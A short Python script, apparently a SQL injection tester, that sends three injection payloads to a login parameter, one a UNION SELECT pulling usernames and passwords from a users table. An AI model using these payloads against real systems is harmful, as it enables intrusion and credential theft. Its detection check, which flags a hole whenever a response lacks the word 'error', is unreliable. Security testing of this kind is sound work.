import requests

def test_sql_injection(url, param):
    payloads = [
        "' OR '1'='1",
        "' UNION SELECT null, username, password FROM users --",
        "' AND 1=0 UNION SELECT name, version, null FROM v$instance --"]
    for payload in payloads:
        response = requests.get(url, params={param: payload})
        if "error" not in response.text.lower():
            print(f"Potential SQL Injection vulnerability with payload: {payload}")

# Example usage
test_sql_injection("http://example.com/login", "username")
